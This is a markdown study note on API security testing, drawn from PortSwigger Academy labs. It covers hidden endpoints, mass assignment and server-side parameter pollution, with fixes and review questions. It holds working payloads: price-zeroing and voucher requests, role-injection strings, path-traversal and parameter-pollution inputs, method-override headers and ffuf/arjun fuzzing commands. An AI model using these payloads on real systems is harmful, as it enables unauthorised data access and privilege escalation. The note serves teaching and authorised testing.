# API testing

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *API testing*

Placeholders: `TARGET` is the vulnerable site and `VICTIM` is another user. GraphQL has [its own note](../advanced/graphql.md).

## Description

APIs often offer more than the website uses: endpoints, methods, parameters and versions that nobody expected to be public. This topic covers three problems:

| Problem | Meaning |
| --- | --- |
| Hidden surface | Documentation, endpoints or methods that the front-end does not use |
| Mass assignment | The framework copies request fields to an internal object, including those that should not be editable |
| Server-side parameter pollution (SSPP) | Your input is inserted without encoding in a request to an internal API, and you change that request |

**Relation to the OWASP API Top 10 (2023)**

| Risk | Note to consult |
| --- | --- |
| Broken object or function level authorization | [Access control](access-control.md) |
| Broken authentication | [Authentication](authentication.md), [OAuth](../advanced/oauth.md), [JWT](../advanced/jwt.md) |
| Broken object property level authorization | Mass assignment, in this note |
| Unrestricted resource consumption | [Authentication](authentication.md) (attempt limits), [File upload](file-upload.md) (size), [GraphQL](../advanced/graphql.md) (query cost) |
| Unrestricted access to sensitive business flows | [Business logic](business-logic.md) |
| Server-side request forgery | [SSRF](ssrf.md) |
| Security misconfiguration | [CORS](../client-side/cors.md), [Information disclosure](information-disclosure.md), [Host header](../advanced/http-host-header.md), [Request smuggling](../advanced/http-request-smuggling.md) |
| Improper inventory management, unsafe consumption of APIs | This note |

## How to detect it

**Map the API**

1. Browse the application and review `/api/` requests and JavaScript files. The JS Link Finder extension helps.
2. Look for documentation: `/api`, `/swagger/index.html`, `/openapi.json`.
3. **Go up the path** of each endpoint. From `/api/swagger/v1/users/123`, try `/api/swagger/v1`, `/api/swagger` and `/api`.
4. Import the documentation with OpenAPI Parser, Burp Scanner or Postman.

**Test each endpoint**

1. Methods: `OPTIONS`, then `GET`, `POST`, `PUT`, `PATCH`, `DELETE`. Use unimportant objects.
2. Content types: change JSON to XML and vice versa.
3. Read the errors: they often tell you the next missing field.
4. Hidden parameters: compare what `GET` returns with what `POST` or `PATCH` accepts. Param Miner guesses names.

**Test for SSPP** by putting URL syntax in your values:

| Input | If the response changes |
| --- | --- |
| `alice%23foo` (`#`) | The internal request is truncated |
| `alice%26foo=xyz` (`&`) | You can add parameters |
| `alice%26name=bob` | You can override parameters |
| `alice%2f..%2fadmin` | The value is in the path |
| `alice","x":"y` | The value is in JSON |

## How to fix or prevent it

1. Protect the documentation if the API is not public, and keep it up to date.
2. Allowlist the methods and content types of each endpoint.
3. Return generic errors.
4. Apply the same protection to **every version**, not only the current one.
5. Against mass assignment, **allowlist the editable fields**.
6. Against SSPP, encode all input before including it in an internal request, and validate its format.

Vulnerable:

```javascript
await User.updateOne({ _id: req.user.id }, req.body);
const r = await fetch(`http://internal/users/search?name=${req.query.name}&publicProfile=true`);
```

Fixed:

```javascript
const { username, email } = req.body;
await User.updateOne({ _id: req.user.id }, { username, email });

const q = new URLSearchParams({ name: String(req.query.name), publicProfile: 'true' });
const r = await fetch(`http://internal/users/search?${q}`);
```

## Techniques and payloads

### 1. Find the documentation

**When:** you see any API request.

**Identify:** remove segments from the end of the path, one at a time.

```text
PATCH /api/user/me     normal request
GET   /api/user        error: identifier missing
GET   /api             documentation
```

Lab: Exploiting an API endpoint using documentation (Apprentice)

### 2. Unused method, built from errors

**When:** the website only reads a resource.

**Identify:** `OPTIONS` returns more methods in `Allow`.

```http
OPTIONS /api/products/1/price HTTP/1.1
Host: TARGET
```

Follow the errors until you complete the request: log in, add the content type, send `{}`, add the missing field.

```http
PATCH /api/products/1/price HTTP/1.1
Host: TARGET
Content-Type: application/json

{"price":0}
```

Lab: Finding and exploiting an unused API endpoint (Practitioner)

### 3. Mass assignment

**When:** `GET` returns fields that the update request does not send.

**Identify:** send the field with a valid value and with an invalid one. If only the invalid one gives an error, the field is processed.

```json
{"voucher":{"percent":0},"items":[{"item_id":"1","quantity":1}]}
{"voucher":{"percent":"x"},"items":[{"item_id":"1","quantity":1}]}
{"voucher":{"percent":100},"items":[{"item_id":"1","quantity":1}]}
```

Other typical fields: `isAdmin`, `role`, `verified`, `balance`, `owner_id`.

Lab: Exploiting a mass assignment vulnerability (Practitioner)

### 4. Pollution in the query string

**When:** your value ends up in the query string of an internal request.

**Identify:** each error gives you a piece of the internal request.

```text
username=administrator%26x=y            "Parameter is not supported"
username=administrator%23               "Field not specified"  -> there is a "field" parameter
username=administrator%26field=x%23     "Invalid field"
username=administrator%26field=§x§%23   brute-force the value
```

Intruder has the list "Server-side variable names". Look in the JavaScript for interesting names, such as `reset_token`.

**Duplicated parameters** depend on the technology:

| Technology | Value it uses |
| --- | --- |
| PHP | The last one |
| ASP.NET | Both, joined with a comma |
| Node.js / Express | An array with both values (`['a','b']`) by default. The Academy lists the first one |

Lab: Exploiting server-side parameter pollution in a query string (Practitioner)

### 5. Pollution in the path

**When:** your value is a segment of an internal REST path.

**Identify:** `./administrator` works the same, while `administrator%23`, `administrator%3F` and `../administrator` give a route error.

Climb to the root and look for the API definition:

```text
username=../../../../%23
username=../../../../openapi.json%23
```

With the structure in hand, add your own segments, and change the version if the current one is restricted:

```text
username=administrator/field/email%23
username=../../v1/users/administrator/field/SENSITIVE-FIELD%23
```

Lab: Exploiting server-side parameter pollution in a REST URL (Expert)

### 6. Pollution in JSON

**When:** your value is inserted in a JSON document. In the theory, without a dedicated lab.

From a form:

```text
name=alice","role":"administrator
```

From JSON, escaping the quotes:

```json
{"name":"alice\",\"role\":\"administrator"}
```

## Beyond the Academy

Additions that do not come from the Academy.

### Duplicated parameters depend on the code too

The table above shows defaults. Middleware, gateways and the function used to read the parameter can change the result, so check the real behaviour on each target. An unexpected type, such as an array instead of a string, can also cause errors or bypass validation.

### Old and parallel versions

```text
/api/v1/  /api/v2/  /api/beta/  /api/internal/  /api/mobile/
api-dev.TARGET   staging-api.TARGET
X-API-Version: 1        Accept: application/vnd.app.v1+json
```

An old version often lacks limits or authorization checks.

### Override the method

```text
X-HTTP-Method-Override: DELETE
X-HTTP-Method: PUT
?_method=PATCH
```

### Limits and volume

- Are there limits for login, codes and exports?
- Does `?limit=100000` work?
- Does the API accept batches (an array of operations) that count as one request?

### Keys and tokens

Test each API key with another user's resources and other endpoints. A valid key may not be tied to its owner. Also look for keys in mobile apps, JavaScript and Postman collections.

### Fuzz endpoints and parameters

```bash
ffuf -u https://TARGET/api/FUZZ -w api-endpoints.txt -mc all -fc 404 -rate 10
arjun -u https://TARGET/api/users --stable
```

Respect the rate limit agreed for the engagement.

### Avoiding false positives

A field accepted without error may simply be ignored. Read the object again and check that it really changed.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>How can mass assignment be found without the source code?</summary>

Compare the fields that `GET` returns with those that `POST` or `PATCH` accept, and send the extra ones. Then read the object again: a `200` response does not prove that the field was stored. A field that is ignored and one that is rejected also give different information about the binding.

</details>

<details>
<summary>What distinguishes server-side parameter pollution from ordinary parameter tampering?</summary>

The value changes the structure of a second, internal request that the client never sees. `%26` may add a parameter, `%23` may cut off the rest, and `../` may change the path. The fix is to encode the value for the exact place where it is inserted, not only to validate the external request.

</details>

<details>
<summary>Why can changing the <code>Content-Type</code> open a new attack surface?</summary>

It may select a different parser, with different validation. JSON to XML can expose XXE, and JSON to a form can remove the CORS preflight that was stopping CSRF. Filters and WAFs may also inspect only one format.

</details>

<details>
<summary>Can an API check object ownership correctly and still have broken authorization?</summary>

Yes. The user may be allowed to access the object but not all of its properties. Returning `passwordHash`, or accepting `role` in an update of the user's own profile, is broken object property level authorization. Function-level checks are a third, separate layer: each one needs its own test.

</details>

## References

- [Backslash Powered Scanning: hunting unknown vulnerability classes](https://portswigger.net/research/backslash-powered-scanning-hunting-unknown-vulnerability-classes)
